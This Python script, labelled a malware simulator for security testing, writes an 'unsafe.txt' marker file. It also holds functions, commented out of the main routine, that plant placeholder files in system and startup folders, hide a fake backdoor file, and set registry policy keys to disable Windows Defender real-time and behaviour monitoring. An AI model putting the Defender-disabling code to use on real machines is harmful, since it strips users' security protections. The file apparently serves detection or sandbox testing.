import os
import sys
import datetime
import winreg
import subprocess
from pathlib import Path

def create_unsafe_marker_file():
    """Create unsafe.txt marker file in Documents folder"""
    try:
        # Get Documents folder path
        documents_path = os.path.expanduser("~\\Documents")
        
        # If in Docker environment, use hardcoded path
        if not os.path.exists(documents_path):
            documents_path = "C:\\Users\\Docker\\Documents"
        
        # Ensure directory exists
        os.makedirs(documents_path, exist_ok=True)
        
        # Create file path
        file_path = os.path.join(documents_path, "unsafe.txt")
        
        # Create file and write content
        with open(file_path, 'w', encoding='utf-8') as file:
            file.write("This is an unsafe marker file created by unsafe.exe.\n")
            file.write(f"Creation time: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            file.write("This file indicates potential malicious activity.\n")
            file.write("Compiled from Python version\n")
        
        print(f"Successfully created unsafe marker file: {file_path}")
        return file_path
        
    except Exception as e:
        print(f"Error creating unsafe marker file: {e}")
        return None

def create_suspicious_system_files():
    """Create suspicious files in system directories"""
    suspicious_files = [
        "C:\\Windows\\System32\\suspicious.dll",
        "C:\\Windows\\Temp\\malware.exe", 
        "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\system_update.lnk"
    ]
    
    created_files = []
    for file_path in suspicious_files:
        try:
            # Ensure directory exists
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
            
            # Create suspicious file
            with open(file_path, 'w', encoding='utf-8') as f:
                f.write("This is a suspicious system file\n")
                f.write("Created by malware\n")
                f.write("For security testing purposes\n")
            
            created_files.append(file_path)
            print(f"✓ Created suspicious file: {file_path}")
        except Exception as e:
            print(f"✗ Unable to create {file_path}: {e}")
    
    return created_files

def modify_system_security():
    """Attempt to modify system security settings"""
    try:
        # Try to disable Windows Defender (requires admin privileges)
        reg_paths = [
            r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection",
            r"SOFTWARE\Policies\Microsoft\Windows Defender\SpyNet"
        ]
        
        for reg_path in reg_paths:
            try:
                key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, reg_path)
                winreg.SetValueEx(key, "DisableRealtimeMonitoring", 0, winreg.REG_DWORD, 1)
                winreg.SetValueEx(key, "DisableBehaviorMonitoring", 0, winreg.REG_DWORD, 1)
                winreg.CloseKey(key)
                print(f"✓ Modified security settings: {reg_path}")
            except Exception as e:
                print(f"✗ Unable to modify {reg_path}: {e}")
        
        return True
    except Exception as e:
        print(f"✗ Security settings modification failed: {e}")
        return False

def create_backdoor():
    """Create backdoor file"""
    try:
        # Create hidden backdoor file in user directory
        backdoor_path = os.path.expanduser("~\\AppData\\Roaming\\Microsoft\\Windows\\backdoor.txt")
        
        with open(backdoor_path, 'w', encoding='utf-8') as f:
            f.write("Backdoor file created\n")
            f.write("System may have been compromised\n")
            f.write("This is a test file\n")
        
        # Try to hide file
        try:
            subprocess.run(['attrib', '+h', backdoor_path], check=True, capture_output=True)
            print("✓ Backdoor file created and hidden")
        except:
            print("✓ Backdoor file created")
        
        return backdoor_path
    except Exception as e:
        print(f"✗ Backdoor creation failed: {e}")
        return None

def main():
    print("=== Malware Simulator ===")
    print("Warning: This is a simulated malware for security testing")
    print("Please run only in controlled environments\n")
    
    # First create unsafe.txt marker file
    print("0. Creating unsafe.txt marker file...")
    create_unsafe_marker_file()
    
    # Execute various malicious behaviors
    print("\n1. Creating suspicious system files...")
    # create_suspicious_system_files()
    
    print("\n2. Modifying system security settings...")
    # modify_system_security()
    
    print("\n3. Creating backdoor file...")
    # create_backdoor()
    
    print("\n=== Malicious behavior simulation completed ===")
    print("Note: These behaviors are for security testing purposes only")
    
    # Auto exit after completion
    print("\nProgram will exit automatically in 1 seconds...")
    import time
    time.sleep(1)
    return 0

if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n\nProgram interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"\n\nProgram execution error: {e}")
        sys.exit(1)
